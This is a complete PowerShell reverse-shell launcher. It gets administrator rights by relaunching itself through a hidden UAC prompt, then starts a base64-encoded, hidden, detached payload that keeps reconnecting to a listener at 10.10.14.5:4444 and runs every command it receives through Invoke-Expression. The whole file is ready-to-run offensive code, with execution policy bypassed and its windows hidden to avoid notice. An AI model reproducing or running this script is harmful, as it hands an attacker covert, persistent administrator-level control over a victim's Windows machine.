#requires -Version 5.1
<#
    Hidden elevated reverse shell launcher.
    Elevated hidden window -> detached hidden payload -> launcher exits.
#>

$ErrorActionPreference = 'Stop'

# ---------------- CONFIG ----------------
$LHOST = '10.10.14.5'
$LPORT = 4444
$RECONNECT_DELAY = 5          # seconds between retries
# ----------------------------------------

$PS = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"

# ---------- 1. self-elevate, hidden ----------
$id  = [Security.Principal.WindowsIdentity]::GetCurrent()
$adm = New-Object Security.Principal.WindowsPrincipal($id)

if (-not $adm.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    $self = if ($PSCommandPath) { $PSCommandPath } else { $MyInvocation.MyCommand.Path }
    Start-Process -FilePath $PS `
        -ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-File',"`"$self`"") `
        -Verb RunAs -WindowStyle Hidden
    exit
}

# ---------- 2. payload ----------
$payload = @'
$ErrorActionPreference = "SilentlyContinue"
$h = "__LHOST__"; $p = __LPORT__; $d = __DELAY__

while ($true) {
    try {
        $c = New-Object System.Net.Sockets.TCPClient
        $c.Connect($h, $p)
        $st  = $c.GetStream()
        $buf = New-Object byte[] 65536
        $pr  = [Text.Encoding]::ASCII.GetBytes("PS " + $env:COMPUTERNAME + "> ")
        $st.Write($pr, 0, $pr.Length); $st.Flush()

        while ($c.Connected) {
            $n = $st.Read($buf, 0, $buf.Length)
            if ($n -le 0) { break }
            $cmd = ([Text.Encoding]::ASCII).GetString($buf, 0, $n).Trim()
            if ($cmd -eq 'exit') { break }
            if ($cmd) {
                $res = (Invoke-Expression $cmd 2>&1 | Out-String)
                $b   = [Text.Encoding]::ASCII.GetBytes($res + "`r`n")
                $st.Write($b, 0, $b.Length); $st.Flush()
            }
            $st.Write($pr, 0, $pr.Length); $st.Flush()
        }
        $c.Close()
    } catch { Start-Sleep -Seconds $d }
}
'@

$payload = $payload.Replace('__LHOST__', $LHOST).Replace('__LPORT__', "$LPORT").Replace('__DELAY__', "$RECONNECT_DELAY")
$b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($payload))

# ---------- 3. launch detached + hidden ----------
Start-Process -FilePath $PS `
    -ArgumentList @(
        '-NoProfile','-NonInteractive','-WindowStyle','Hidden',
        '-ExecutionPolicy','Bypass','-EncodedCommand',$b64
    ) `
    -WindowStyle Hidden -LoadUserProfile:$false

exit
